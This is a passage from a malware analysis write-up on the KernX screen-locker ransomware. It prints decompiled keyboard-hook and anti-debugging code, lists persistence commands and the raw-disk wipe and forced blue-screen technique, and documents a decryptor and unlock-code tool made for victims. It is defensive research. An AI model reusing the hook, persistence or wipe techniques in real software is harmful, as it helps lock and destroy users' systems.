## 10. `KeyboardHook` (was `FF076310`) - low-level keyboard hook

This component installs a global low-level keyboard hook
(`WH_KEYBOARD_LL`, hook ID `13`) and suppresses selected key-down events
that could allow the user to leave or close the lock screen. The
relevant API import is:

``` csharp
[DllImport("user32.dll", CharSet = CharSet.Auto, EntryPoint = "SetWindowsHookEx", SetLastError = true)]
private static extern IntPtr SetWindowsHookEx(int idHook, KeyboardHook.LowLevelKeyboardProc callback, IntPtr moduleHandle, uint threadId);  // was B2AFE6A1
```

`Install()` returns immediately if a hook handle is already present. If
installation fails, the exception is logged as `keyboard hook failed:`
and the locker continues running:

``` csharp
public static void Install()  // was 6EB74C3F
{
    if (CallProxy.Targets[41 /*IntPtr !=*/](KeyboardHook.hookHandle, CallProxy.Targets[243 /*IntPtr.Zero*/]()))
    {
        return;
    }
    try
    {
        KeyboardHook.hookHandle = KeyboardHook.SetHook(KeyboardHook.hookDelegate);
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("keyboard hook failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
}
```

`SetHook()` obtains the current process's main module handle and passes
it to `SetWindowsHookEx(13, callback, moduleHandle, 0)`:

``` csharp
private static IntPtr SetHook(KeyboardHook.LowLevelKeyboardProc callback)  // was 4B3CD112
{
    IntPtr hook;
    using (Process process = CallProxy.Targets[363 /*Process.GetCurrentProcess*/]())
    {
        using (ProcessModule processModule = CallProxy.Targets[397 /*Process.MainModule*/](process))
        {
            hook = KeyboardHook.SetWindowsHookEx(13, callback, KeyboardHook.GetModuleHandle((processModule != null) ? ProcessModuleShim.GetModuleName(processModule) : null), 0U);
        }
    }
    return hook;
}
```

The callback delegate is stored in a static read-only field, keeping it
referenced for the lifetime of the class and preventing it from being
garbage-collected while the hook is installed:

``` csharp
private static readonly KeyboardHook.LowLevelKeyboardProc hookDelegate = new KeyboardHook.LowLevelKeyboardProc(KeyboardHook.HookProc);  // was 5A185D10
```

**Hook callback and key filtering.** The callback processes only
`WM_KEYDOWN` (`256`) and `WM_SYSKEYDOWN` (`260`) messages. It reads the
virtual-key code from the beginning of the `KBDLLHOOKSTRUCT` through
`MarshalShim.ReadInt32(lParam)` (**\[inferred\]**, likely equivalent to
`Marshal.ReadInt32`). If `ShouldBlock()` returns `true`, the callback
returns `1`, preventing the event from being passed to the next hook:

``` csharp
private static IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam)  // was C000B694
{
    if (nCode >= 0 && (CallProxy.Targets[165 /*IntPtr ==*/](wParam, CallProxy.Targets[267 /*new IntPtr*/](256)) || CallProxy.Targets[165 /*IntPtr ==*/](wParam, CallProxy.Targets[267 /*new IntPtr*/](260))) && KeyboardHook.ShouldBlock(MarshalShim.ReadInt32(lParam)))
    {
        return CallProxy.Targets[267 /*new IntPtr*/](1);
    }
    return KeyboardHook.CallNextHookEx(KeyboardHook.hookHandle, nCode, wParam, lParam);
}

// Token: 0x06000023 RID: 35 RVA: 0x0016DB78 File Offset: 0x0016BF78
private static bool ShouldBlock(int virtualKey)  // was B897359E
{
    bool altDown = (CallProxy.Targets[235 /*Control.ModifierKeys*/]() & Keys.Alt) > Keys.None;
    bool ctrlDown = (CallProxy.Targets[235 /*Control.ModifierKeys*/]() & Keys.Control) > Keys.None;
    return virtualKey == 16 || virtualKey == 160 || virtualKey == 161 || (virtualKey == 91 || virtualKey == 92) || (virtualKey == 9 && altDown) || (virtualKey == 115 && altDown) || (virtualKey == 27 && altDown) || (virtualKey == 27 && ctrlDown);
}
```

  -----------------------------------------------------------------------
  Blocked key-down                          Virtual key
  ----------------------------------------- -----------------------------
  Shift (generic, left, right)              16, 160, 161

  Left / right Windows key                  91, 92

  Alt + Tab                                 9

  Alt + F4                                  115

  Alt + Esc                                 27

  Ctrl + Esc (this also stops Ctrl +        27
  Shift + Esc, because the Esc is what is   
  tested)                                   
  -----------------------------------------------------------------------

Shift is blocked unconditionally. This prevents the five-press Shift
shortcut from opening the Sticky Keys prompt. The unlock-code comparison
is case-insensitive, so the user does not need to hold Shift to enter
uppercase characters. `Ctrl`+`Alt`+`Del` is handled by the secure
attention sequence and cannot be intercepted by this ordinary low-level
keyboard hook.

`Uninstall()` is called by `StopLockEnforcement()`. The latter appears
to be part of the unlock path **\[inferred\]**, but its caller is
located in an asynchronous state machine that was not included in the
supplied code:

``` csharp
public static void Uninstall()  // was 8BAA6FAF
{
    if (CallProxy.Targets[165 /*IntPtr ==*/](KeyboardHook.hookHandle, CallProxy.Targets[243 /*IntPtr.Zero*/]()))
    {
        return;
    }
    KeyboardHook.UnhookWindowsHookEx(KeyboardHook.hookHandle);
    KeyboardHook.hookHandle = CallProxy.Targets[243 /*IntPtr.Zero*/]();
}
```

------------------------------------------------------------------------

## 11. `DebuggerCheck` (was `990E86A5`) - debugger check

This component exposes a single method that returns a Boolean value:

``` csharp
internal static bool IsDebuggerAttached()  // was CF1DAB88
{
    uint maskedConstant = 3022931236U;
    object[] targets = CallProxy.Targets;
    maskedConstant &= 1644351749U;
    int proxyIndex = (int)(maskedConstant + 3757948914U);
    maskedConstant = 1554119338U + maskedConstant;
    return targets[proxyIndex]();
}
```

The method performs arithmetic on constants to calculate **index 246**
in the call-proxy table (`3022931236 & 1644351749 = 537018628`; adding
`3757948914` and interpreting the result as a signed 32-bit integer
produces `246`). It then invokes the delegate at that index without
arguments and returns the result. Given that the caller interprets
`true` as an attached debugger, the target is likely
`System.Diagnostics.Debugger.IsAttached` **\[inferred\]**. This should
be confirmed by examining where `CallProxy.Targets[246]` is initialized.

`Debugger.IsAttached` reports whether a managed debugger is attached. It
should not be treated as a general-purpose detector for every native
debugging tool. The only identified call site is in the `FormWinlocker`
constructor (Section 1.1): when the check returns `true`, the program
logs `debugger attached — exit` and terminates through
`Environment.Exit(0)`.

# IOCs

Evidence tags: **[code]** = read directly in the decompiled code; **[inferred]** = deduced from context.

## File system

| Path | Role | Evidence |
|------|------|----------|
| `C:\ProgramData\Microsoft\Windows\WinHost\` | Install directory | [code] |
| `C:\ProgramData\Microsoft\Windows\WinHost\winhost.exe` | Copy of the locker (service, task and Run target) | [code] |
| `C:\ProgramData\Microsoft\Windows\WinHost\winsvc.exe` | Launcher payload (from resource `...Payload.launcher.exe`) | [code] |
| `C:\ProgramData\Microsoft\Windows\WinHost\winhostctl.exe` | Watchdog payload (from resource `...Payload.watchdog.exe`) | [code] |
| `C:\ProgramData\Microsoft\Windows\WinHost\winhostmon.exe` | Second watchdog payload (from resource `...Payload.watchdog2.exe`) | [code] |
| `C:\ProgramData\Microsoft\Windows\WinHost\sys_id.dat` | Victim ID, 11 bytes: `HW:` + 8 hex characters | [code] |
| `C:\ProgramData\Microsoft\Windows\winhost.exe` | Second copy of the locker (Active Setup #2, `WinHostAgent`) | [code] |
| `C:\Windows\Temp\winhostsvc.exe` | Third copy (`RunOnce` `*!WinHostTemp`, `Windows\Load`) | [code] |
| `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\winhost.exe` | Startup-folder copy | [code] |
| `<original file name>.wlkr.tmp` | Temporary output of the encryptor; left behind next to the original if encryption was interrupted | [code] |

## Processes and mutex

| Type | Value | Notes |
|------|-------|-------|
| Process | `winhost` | The locker, started from the service, task, Run or Startup entries. |
| Process | `winhostctl`, `winhostmon` | Watchdogs. The locker kills both by name on uninstall. |
| Mutex | `Global\WinHostSvc_Session` | Created in the form constructor with two arguments and the result is not checked, so it is a marker other processes can look for, not a single-instance guard [inferred]. |
| Command line | `winhost.exe --service` | The service's `binPath`. |

## Persistence

| Mechanism | Indicator | Data / notes | Evidence |
|-----------|-----------|--------------|----------|
| Service | `WinHostSvc` | Display name `Windows Host Service`, `binPath= "\"...\WinHost\winhost.exe\" --service"`, `start= auto`, `obj= LocalSystem`. Failure actions: restart after 5 s, three times, reset after 86400 s. Russian description: `Обеспечивает поддержку узловых процессов и системных компонентов Windows.` Created with `sc.exe` (`create`, `config`, `description`, `failure`, `start`). Only installed if `...\WinHost\winhost.exe` exists. | [code] |
| Scheduled task | `WindowsHostMaintenance` | `schtasks /create /sc onlogon /tn "WindowsHostMaintenance" /tr "<winhost.exe>" /rl highest /f`. Normal boot only, not safe mode. | [code] |
| Run (HKLM and HKCU) | `...\CurrentVersion\Run` → `WinHostSvc` | `"C:\ProgramData\Microsoft\Windows\WinHost\winhost.exe"` | [code] |
| Run (HKLM) | `...\CurrentVersion\Run` → `WinHostAgent` | `"C:\ProgramData\Microsoft\Windows\winhost.exe"` | [code] |
| RunOnce (HKLM) | `...\CurrentVersion\RunOnce` → `*!WinHostSvc` | `"...\WinHost\winhost.exe"`. The `*` makes it run in safe mode too. | [code] |
| RunOnce (HKLM) | `...\CurrentVersion\RunOnce` → `*!WinHostTemp` | `"C:\Windows\Temp\winhostsvc.exe"` | [code] |
| RunOnce (HKLM) | `*!WinHostCtl`, `*!WinHostMon` | The cleanup code removes these, but they are not written by the supplied classes; probably written by the watchdogs. | [inferred] |
| Active Setup | `HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{4A2CF1A3-BE45-4B1C-9E2D-6F1A2B3C4D5E}` | Default value `Windows Host Service`, `StubPath` = `"...\WinHost\winhost.exe"`, `Version` = `1,0,0,0` | [code] |
| Active Setup | `...\Installed Components\{7F3C2D1A-8B4E-4F9C-A0D2-9E8D7C6B5A49}` | Default value `Windows Host Agent`, `StubPath` = `"C:\ProgramData\Microsoft\Windows\winhost.exe"`, `Version` = `1,0,0,0` | [code] |
| Winlogon | `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` → `AppSetup` | `...\WinHost\winhost.exe` is appended to the existing value, comma-separated (or set if empty). | [code] |
| Windows Load | `HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows` → `Load` | `C:\Windows\Temp\winhostsvc.exe` | [code] |
| Startup folder | all-users `Start Menu\Programs\StartUp\winhost.exe` | See [File system](#file-system). | [code] |

## Registry state

| Key | Value | Type | Content |
|-----|-------|------|---------|
| `HKCU\Software\Microsoft\Windows\CurrentVersion\WinHost\Countdown` | `SecondsLeft` | DWORD | Remaining seconds of the 24 h countdown. Written every 15 s while the locker runs. Only the remaining time is stored, so the countdown only runs while the locker runs. |

## Encrypted-file artefacts

| Property | Value |
|----------|-------|
| Cipher | AES-256-CBC, PKCS7 padding |
| Key | SHA-256 of `<victim ID as stored> + "KernX_Salt_2026"` (raw 32 bytes) |
| Header | ASCII `WLKR` (`57 4C 4B 52`) |
| Layout | `WLKR` (4 bytes) + random IV (16 bytes) + ciphertext |
| Size | `20 + 16 * (floor(n / 16) + 1)` bytes for an `n`-byte original |
| Names | File names and extensions are **not** changed. |
| Already-encrypted test | file length ≥ 20 bytes and first 4 bytes equal `WLKR` |
| Not encrypted | everything under `...\WinHost\`, the locker's own exe, `*.wlkr.tmp`, reparse points (junctions and symlinks are not followed), and one more excluded path set by the `Program` class (not supplied) |

## Embedded resources and hard-coded strings

| Type | Value | Notes |
|------|-------|-------|
| Resource name | `Winlocker___2_Kernx_.Payload.launcher.exe` | Dropped as `winsvc.exe`. |
| Resource name | `Winlocker___2_Kernx_.Payload.watchdog.exe` | Dropped as `winhostctl.exe`. |
| Resource name | `Winlocker___2_Kernx_.Payload.watchdog2.exe` | Dropped as `winhostmon.exe`. |
| Unlock-code salt | `KernX_Lab` | Same in every build. |
| Key salt | `KernX_Salt_2026` | Same in every build. |
| Victim ID prefix | `HW:` | Prefix inside `sys_id.dat`. |
| Failure ID | `00000000` | Returned when ID generation throws. |
| Log string | `debugger attached — exit` | Note the em dash. |
| Log string | `keyboard hook failed:` | |
| Log string | `countdown was expired` | |
| Log string | `video skipped (safe mode)`, `video skipped (previous crash)`, `video playing` | |

## Lock-screen strings

| English | Russian |
|---------|---------|
| `Your files are locked!` | `Ваши файлы заблокированы!` |
| `Enter the unlock code:` | `Введите код для разблокировки:` |

## Operator and contact

| Type | Value | Notes |
|------|-------|-------|
| Telegram handle | `@AntiBurzui` | Shown on the lock screen. |
| Telegram channel | `t.me/KernX_Lab` | Shown on the lock screen. Not a link here. |
| Label | `(Telegram)` | Shown next to the channel. |

## Behavioural indicators

| Behaviour | Detail |
|-----------|--------|
| Raw disk write | Opens `\\.\PhysicalDriveN` (the disk holding `C:`, or disk `0` if the lookup fails) with read and write access, sends two `DeviceIoControl` calls, and writes **10 MiB of zeros** to it. Whether the write succeeds on a live system was not verified, because Windows normally blocks raw writes into mounted-volume sectors. |
| Forced blue screen | `RtlAdjustPrivilege(19)` (`SeShutdownPrivilege`), then `NtRaiseHardError(0xC0000022, ..., 6)`. It runs after the `try/catch`, so it happens even if the wipe failed. |
| Triggers | 4th wrong unlock code, 3rd attempt to close the window, countdown reaching zero. |
| Keyboard hook | `WH_KEYBOARD_LL` (id 13) swallowing Shift, left and right Windows keys, Alt+Tab, Alt+F4, Alt+Esc and Ctrl+Esc. |
| Windows | Full-screen top-most form, black forms on the other monitors, a Windows Media Player ActiveX window behind the form (skipped in safe mode or after an earlier crash). The z-order timer fires every 200 ms and the focus timer every 250 ms. |
| Anti-analysis | `Debugger.IsAttached`-style check once in the form constructor, followed by `Environment.Exit(0)` **[inferred]**. Detects a managed debugger only. |
| Process kills | `winhostctl` and `winhostmon` are killed on uninstall. |
| Command lines | `sc.exe create/config/description/failure/start/stop/delete WinHostSvc ...`, `schtasks.exe /create /sc onlogon /tn "WindowsHostMaintenance" ...` |



## Why Are You Still Reading This?

At this point, that's a perfectly reasonable question. After all, going through these endless and rather boring lines of code might give you a psychological disorder — just like the one I probably developed while writing all of this.

But let's get back to cybersecurity and, more importantly, mental health.

I'd like to help people who have found themselves in an unpleasant situation: they've lost access to their valuable files and are now facing the choice of either accepting the loss or paying a ransom. Well, you don't have to do either.

I've got a solution for you. For the low, low price of just $99.99, available this Friday only, you can get yourself a deal...

Just kidding. Remember what I said about my psychological state?

In all seriousness, I've written a decryptor in Python. You can find it in this repository. Let's take a look at how to use it and, more importantly, what it actually does.

# kernx_tool.py - KernX unlock-code generator and file decryptor

Recovers files encrypted by the **"Winlocker (#2 Kernx)" / KernX** locker and computes the on-screen unlock code. It works on folders, mounted volumes and forensic disk images, and it never writes to the source: recovered plaintext goes to a separate `--out` folder with the original folder structure.

## Installation

### Kali / Debian / Ubuntu

```bash
sudo apt update
sudo apt install python3 python3-cryptography sleuthkit
python3 kernx_tool.py --help
```

If you prefer a virtual environment (needed when pip refuses to install system-wide with an "externally managed environment" error):

```bash
sudo apt install python3 python3-venv sleuthkit
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
python kernx_tool.py --help
```

### Windows

1. Install Python 3.7+ from python.org and tick "Add python.exe to PATH".
2. In PowerShell, in the folder with the script:

```powershell
py -m pip install -r requirements.txt
py kernx_tool.py --help
```

### macOS

```bash
brew install python sleuthkit
python3 -m pip install -r requirements.txt
```

## What you need before you start: the ID

1. **The lock screen** shows `ID: xxxx-xxxx`.
2. **`sys_id.dat`** holds `HW:xxxxxxxx`:
   - `C:\ProgramData\Microsoft\Windows\WinHost\sys_id.dat` (current builds)
   - `C:\ProgramData\KernX\sys_id.dat` (older builds)

The tool accepts any of these spellings, upper or lower case: `bb3973e9`, `bb39-73e9`, `ID: bb39-73e9`, `HW:bb3973e9`, or a **path to the `sys_id.dat` file**.
If the file is gone and the lock screen is not available, the ID can only be recomputed from the machine's hardware values; this tool does not do that.

## Usage

```
python3 kernx_tool.py code    <ID>
python3 kernx_tool.py scan    <file-or-folder> [...]
python3 kernx_tool.py decrypt --id <ID> --out <dir> <file-or-folder> [...]

python3 kernx_tool.py scan    --image <img> [--offset SECTORS] [--imgtype T] [--prefix Users/]
python3 kernx_tool.py decrypt --id <ID> --out <dir> --image <img> [--offset SECTORS] [--imgtype T] [--prefix Users/]
```

### Options

| Option | Commands | Meaning |
|--------|----------|---------|
| `--id ID` | `decrypt` | The victim ID (any spelling above, or the path to `sys_id.dat`). Required. |
| `--out DIR` | `decrypt` | Where plaintext is written. Required. Must be on a **different** drive than the evidence and must not contain the image. |
| `--force` | `decrypt` | Overwrite files that already exist in `--out`. Without it they are skipped, so a run can be repeated or resumed. |
| `--image IMG` | `scan`, `decrypt` | A disk image or block device, read through the Sleuth Kit. Without it the positional paths are used. |
| `--offset N` | `scan`, `decrypt` | Sector where the NTFS volume starts (the number `mmls` shows). Skips partition detection. Needed when the partition table is gone and automatic detection fails. |
| `--imgtype T` | `scan`, `decrypt` | Sleuth Kit image type passed as `-i` (`raw`, `ewf`, `vmdk`, `vhd`, ...). Normally detected automatically. |
| `--prefix P` | `scan`, `decrypt` | Image mode only. Only paths that start with `P`, for example `Users/`. Case-insensitive; paths are relative to the volume root, with no leading slash. |
| `-v`, `--verbose` | `scan`, `decrypt` | `scan` lists every encrypted file; `decrypt` lists every file it recovered. |
| `paths` | `scan`, `decrypt` | Files or folders to process (folder mode). |

### 1. Unlock code (`code`)

```bash
python3 kernx_tool.py code bb3973e9
```

```
ID           : bb3973e9
unlock code  : 4E5D2D38
if rejected  : B7FE20E7   (same ID hashed in the other case)
note: the 4th wrong code almost certainly triggers the disk wipe + forced BSOD - stop after 3.
```
<p align="center">
<img width="665" height="98" alt="Screenshot_267" src="https://github.com/user-attachments/assets/825a6aca-608f-4d47-a35f-dbcd503c6472" />
</p>
<p align="center">
  Figure 8
</p>

<p align="center">
<img width="803" height="473" alt="Screenshot_269" src="https://github.com/user-attachments/assets/7547edce-408a-4599-81aa-ac0cd2586eb7" />
</p>
<p align="center">
  Figure 9
</p>

The code is `SHA-256(ID + "KernX_Lab")`, first 8 hex characters, upper case. Which letter case of the ID the locker hashes could not be settled from the decompiled code, so the tool prints both hashes: the first for the ID in upper case, the second in lower case. If both are the same (an ID with no letters) only one line is shown.

**Read this before typing a code into the lock screen:**

- The 4th wrong code wipes the first 10 MiB of the disk and forces a blue screen. The 3rd attempt to close the window does the same. Two candidate codes fit inside the three safe attempts, but do not guess beyond them.
- Image the disk first and work on the copy. Booting the original disk starts the locker again.
- While using the code, wait little bit when you see decrypting phrase.
- If you hit enter and nothing happen, take other code. It's mean that first is wrong.

### 2. Find encrypted files (`scan`)

`scan` needs no ID and does not decrypt. It counts files that start with the `WLKR` header and lists leftover `*.wlkr.tmp` files.

```bash
python3 kernx_tool.py scan /mnt/evidence/Users
python3 kernx_tool.py scan -v /mnt/evidence/Users
python3 kernx_tool.py scan --image disk.dd --prefix Users/
```

### 3. Decrypt a folder or mounted volume

Mount the image **read-only** (or point at a copy), then:

```bash
python3 kernx_tool.py decrypt --id bb3973e9 --out /cases/kernx/recovered /mnt/evidence/Users
python3 kernx_tool.py decrypt --id sys_id.dat --out /cases/kernx/recovered -v /mnt/evidence
```

### 4. Decrypt straight from a disk image

No mounting is needed. The Sleuth Kit reads the image and the tool streams each file through `icat`.

```bash
# raw / dd image (for example Tableau TX1 output), whole disk
python3 kernx_tool.py scan    --image /cases/img/disk.dd
python3 kernx_tool.py decrypt --id bb3973e9 --out /cases/kernx/recovered --image /cases/img/disk.dd

# only user profiles
python3 kernx_tool.py decrypt --id bb3973e9 --out /cases/kernx/recovered --image /cases/img/disk.dd --prefix Users/

# E01 image
python3 kernx_tool.py decrypt --id bb3973e9 --out /cases/kernx/recovered --image /cases/img/disk.E01

# a known NTFS start sector, no detection
python3 kernx_tool.py decrypt --id bb3973e9 --out /cases/kernx/recovered --image disk.dd --offset 1054720
```

How it finds the volumes, in this order:

1. If `--offset` is given, it checks that there is an NTFS file system there and uses only that.
2. Otherwise it reads the partition table with `mmls` and keeps every partition that `fsstat` reports as NTFS.
3. If there is no table but the image starts with NTFS, it treats the image as one volume (a partition image).
4. If that fails too and the image is **raw**, it scans the image for NTFS boot sectors (see the next section).

<p align="center">
<img width="697" height="641" alt="Screenshot_268" src="https://github.com/user-attachments/assets/e9f2f80c-7336-41a3-90ec-03298a944cef" />
</p>
<p align="center">
  Figure 10
</p>

Only allocated, regular files are processed. Deleted entries and NTFS alternate data streams are skipped.

Limits of that scan:

- A volume that starts at any other offset is not found. Find the start sector yourself and pass `--offset`.
- A volume whose own boot sector fell inside the wiped 10 MiB is not found by this scan (the tool does not use NTFS's backup boot sector). On a typical Windows layout the first partitions (EFI, System Reserved, MSR, Recovery) sit in that area and the C: volume starts after it, but check your disk.
- The scan reads the image file itself. It does not work through E01, VMDK or VHD, and for a split raw image it only covers the first segment. Use `--offset` for those, or first expose the image as one raw file (see below).

## Which images it accepts

The tool does not parse image formats itself. Everything goes through the Sleuth Kit, so the accepted formats are whatever your `mmls` / `fls` / `icat` can open.

| Source | Works? | Notes |
|--------|--------|-------|
| **Raw / dd** (`.dd`, `.raw`, `.img`, `.bin`) | Yes | Full support, including the boot-sector scan when the table is wiped. Tableau TX1 "raw DD" output is this format. |
| **Block device** (`/dev/sdX`, `/dev/nbd0`, `/dev/mapper/...`) | Yes | Treated as raw. Needs read permission (usually root). Use a hardware write blocker or a read-only attach. |
| **E01 / EWF** | Yes, if your Sleuth Kit has libewf | Kali and Debian packages normally do. Check with `mmls -i list`. If the partition table was wiped, pass `--offset`. |
| **Split raw** (`.001 .002 ...`, `.aa .ab ...`) | Probably | Give the first segment and the Sleuth Kit looks for the others. Confirm with `mmls` on your set before a long run. A wiped table needs `--offset`. |
| **Segmented E01** (`.E01 .E02 ...`) | Yes, if libewf is present | Give the first segment. |
| **VMDK, VHD** | If the build has libvmdk / libvhdi | Check `mmls -i list`. Pass `--imgtype vmdk` or `--imgtype vhd` if detection fails. A wiped table needs `--offset`. |
| **AFF / AFD / AFM** | If the build has afflib | Same approach. |
| **VHDX, QCOW2, VDI** and other formats the Sleuth Kit cannot read | Via qemu-nbd | `sudo modprobe nbd`, `sudo qemu-nbd -r -c /dev/nbd0 disk.qcow2`, then `--image /dev/nbd0`. `-r` attaches it read-only. (Not tested here.) |
| **Any image through `ewfmount` / `xmount`** | Yes | These expose the image as one raw file (`ewf1`). Pass that file as `--image` and the boot-sector scan works too. |
| **Mounted volume or extracted folder** | Yes | Folder mode, no Sleuth Kit needed. Mount read-only. |
| **Single-partition image** | Yes | Treated as one volume starting at sector 0. |
| **Whole-disk image** with MBR or GPT | Yes | Every NTFS partition is processed. |

Not handled:

- **File systems other than NTFS** (FAT, exFAT, ReFS, ext4, APFS ...). Only NTFS volumes are detected.
- **Encrypted volumes** (BitLocker, VeraCrypt, LUKS). The Sleuth Kit does not see NTFS inside them. Unlock or decrypt first and pass that file as `--image`.
- **Dynamic disks, Storage Spaces, RAID sets** that the partition table does not describe plainly.
- **Memory dumps** and anything that is not a disk.

## What the tool does and does not do

- **Nothing is written to the source.** Folder mode only reads; image mode reads through `fls` and `icat`. Output lives under `--out`.
- **Files are recovered as plaintext copies.** The original names and folders are kept, and `..` in a path is replaced by `_`.
- **Timestamps are not restored.** Recovered files get the time of the decryption run, not the original modification times.
- **Only files still present are recovered.** The locker replaces each original with the encrypted copy, which frees the original's disk clusters without wiping them. The plaintext may still be in unallocated space, and Volume Shadow Copies may hold earlier versions. This tool reads neither; use carving or shadow-copy tools for that.
- **Exit status.** A run exits with 0 even if some files printed `FAIL`; read the summary lines. Fatal problems (bad ID, no key fits, missing tools, bad `--offset`) exit with 1 and a message.
- **Speed.** In image mode every candidate file starts one `icat` process, so a large volume takes a while. Use `--prefix Users/` to limit the work.
- **Disk space.** Plan for the total size of the recovered files on the `--out` drive.

## Limitations

- Written for the KernX format only: header `WLKR`, a 16-byte IV, AES-256-CBC with PKCS7, key `SHA-256(ID + "KernX_Salt_2026")`. Other locker families, or a build that changes the salts, will not match.
- A file is only recognised by its `WLKR` header and a size that fits. A user file that happens to start with those four bytes and has a fitting size would be tried too and reported as `FAIL`.
- NTFS only; images need the Sleuth Kit; see [Which images it accepts](#which-images-it-accepts).
- No 4Kn-specific handling: the tool does not pass a sector-size option to the Sleuth Kit, and its boot-sector scan assumes 512-byte sectors. If detection fails on a 4K-native disk, find the volume start yourself and use `--offset`.
- The case question for the unlock code is open (two candidate codes are printed try both).



## Final Thoughts

We're coming to the end of this research, and I'd like to share a few thoughts about the work.

It was an interesting experience to take this piece of software apart, bit by bit. Sometimes frustrating, but mostly interesting and exciting. It was fun to peel back the layers of VMProtect's mystery and spend countless hours trying to decrypt those mangled files until everything finally worked.

Feel free to use or improve the decryption tool, and make use of the YARA rules if you find them useful.

Now, let's finally answer the questions that have been hanging in the air since the very beginning (although I'm not sure you still remember what started all of this).

So, this is not some all-powerful zero-day exploit for Telegram, nor is it a stealthy, previously unknown RCE. It's just a ransomware sample with a cool appearance.

I wouldn't call it a perfect example of ransomware, either. It's relatively easy to reverse engineer, largely thanks to the programming language it was written in. Reverse engineering a C# application is pure joy. You don't have to spend hours digging through assembly, jumping back and forth in a debugger, and trying to make sense of disassembled instructions. The decompiled source code gives you a much clearer starting point.

After the analysis, I can point out several weaknesses in this ransomware.

### 1. Cryptography

First of all, the cryptography is its weakest spot.

The file-encryption key can be recomputed using information available on the victim's machine. The key is derived as:

```text
SHA-256(ID + "KernX_Salt_2026")
```

The salt is hardcoded, while the ID is stored in `sys_id.dat` and displayed on the lock screen. The operator does not hold any secret required for decryption, which means files can be decrypted without their involvement.

The unlock code can also be calculated by anyone. It consists of the first eight hexadecimal characters of:

```text
SHA-256(ID + "KernX_Lab")
```

The validation is performed locally, with no server-side verification.

Another weakness is that the original files are not securely wiped. Each file is encrypted into a temporary file named `<file>.wlkr.tmp` and then swapped with the original using `File.Replace`. The original file's clusters are merely freed, rather than securely overwritten. As a result, carving unallocated space may potentially recover the original files.

### 2. Disk Wiping

The second weakness is that the disk-wiping routine is not nearly as destructive as it might appear.

The punishment routine zeroes only the first 10 MiB of `\\.\PhysicalDriveN`. On a typical GPT/UEFI disk, this destroys the protective MBR, the primary GPT header and partition-entry array, and the beginning of the EFI System Partition.

However, the Windows partition normally starts well beyond the first 10 MiB, meaning that most user data is likely to remain untouched. The backup GPT structures at the end of the disk should also survive, making it possible to reconstruct the partition table.

In practice, this is more likely to make Windows unbootable, trigger a BSOD, or force the system into recovery mode than to cause irreversible destruction of the entire disk.

### 3. Detection

The ransomware is also relatively easy to detect.

Some useful indicators include:

- The service `WinHostSvc`, the scheduled task `WindowsHostMaintenance`, and paths under `C:\ProgramData\Microsoft\Windows\WinHost\`.
- The payload names `winsvc.exe`, `winhostctl.exe`, and `winhostmon.exe`, along with the associated registry keys.
- The mutex `Global\WinHostSvc_Session`, both hardcoded salts, and the strings `@AntiBurzui` and `t.me/KernX_Lab`.

These indicators are covered by the IOC tables and YARA rules included in this repository.

Persistence is also spread across numerous locations: `Run`, `RunOnce`, Active Setup, Winlogon `AppSetup`, `Windows\Load`, a service, and a scheduled task. This makes the ransomware rather noisy and gives defenders several opportunities to spot it.

Overall, it works and does its job. A good sample to take apart.

I hope you enjoyed reading this article and found what you came here for.

Thanks for reading.

**Later, chooms.**

